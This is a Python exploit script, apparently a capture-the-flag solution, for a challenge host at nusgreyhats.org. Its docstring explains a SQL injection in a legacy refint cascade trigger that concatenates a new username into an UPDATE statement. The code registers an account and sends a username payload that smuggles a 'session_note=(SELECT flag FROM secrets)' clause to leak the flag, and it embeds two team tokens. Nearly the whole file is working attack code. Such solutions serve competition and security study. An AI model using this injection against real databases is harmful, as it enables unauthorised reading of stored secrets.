#!/usr/bin/env python3
"""SeeTeeEffedIn — refint cascade trigger SQL injection.

The private-rename does a parameterized UPDATE on player_usernames, which is
safe. But that UPDATE fires the legacy `refint` C-extension trigger
`check_foreign_key(1, 'cascade', 'username', 'user_sessions', 'username')`,
which builds `UPDATE user_sessions SET username = '<new value>' WHERE ...`
by *string-concatenating* the new username (contrib/spi/refint.c does not
escape). A single quote in the private username breaks out and lets us append
`session_note=(SELECT flag FROM secrets)`. RLS on `secrets` is satisfied because
our app.player_id GUC is set, so the subquery returns OUR row = CHALLENGE_FLAG.
fetch_session then returns session_note in the response.
"""
import random
import re
import string
import sys

import requests

BASE = "http://challs.nusgreyhats.org:34567"
# Token captured at intake (README / meta.yml). The screenshot token in the
# task message differed slightly; try the canonical one first, then fall back.
TOKENS = [
    "tt_0N2QPl7lE9x9XLcYQOThVxwsOsMjxgRvvUysQGSZPxo",  # README/meta (canonical)
    "tt_0N2QP17lE9xXLcYQOThVxwOsMjxgRvUysQGSZPxo",     # screenshot (fallback)
]


def make_poster(team_token):
    def post(path, body, session_token=None):
        headers = {"X-Team-Token": team_token, "Content-Type": "application/json"}
        if session_token:
            headers["X-Session-Token"] = session_token
        r = requests.post(BASE + path, json=body, headers=headers, timeout=10)
        print(path, r.status_code, r.text[:200])
        r.raise_for_status()
        data = r.json()
        if data.get("status") != "success":
            raise RuntimeError(data)
        return data["data"]
    return post


def exploit(team_token):
    post = make_poster(team_token)
    suffix = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))
    pub = "u" + suffix
    priv = "p" + suffix
    password = "Password123!" + suffix

    reg = post("/api/register", {
        "public_username": pub,
        "private_username": priv,
        "password": password,
        "display_name": "ctf",
        "bio": "hi",
    })
    session_token = reg["session_token"]

    # Inject through the new private username. refint will emit:
    #   UPDATE user_sessions SET username = '<pub>', session_note=(SELECT flag FROM secrets) WHERE username=$1 -- ...'
    payload = f"{pub}', session_note=(SELECT flag FROM secrets) WHERE username=$1 --"
    profile = post("/api/profile/private-rename", {"username": payload}, session_token)

    note = profile["session_note"]
    print("\nLeaked session_note:", note)
    m = re.search(r"(grey\{[^}]+\}|[A-Za-z0-9_]+\{[^}]+\})", note)
    return m.group(1) if m else None


def main():
    last_err = None
    for tok in TOKENS:
        print(f"=== trying token {tok[:14]}... ===")
        try:
            flag = exploit(tok)
            if flag:
                print("\nFLAG:", flag)
                return 0
            print("(no flag matched in session_note)")
        except Exception as e:  # noqa: BLE001
            last_err = e
            print("token failed:", repr(e)[:300])
    print("\nNo flag obtained.", "last error:", repr(last_err)[:300] if last_err else "")
    return 1


if __name__ == "__main__":
    sys.exit(main())
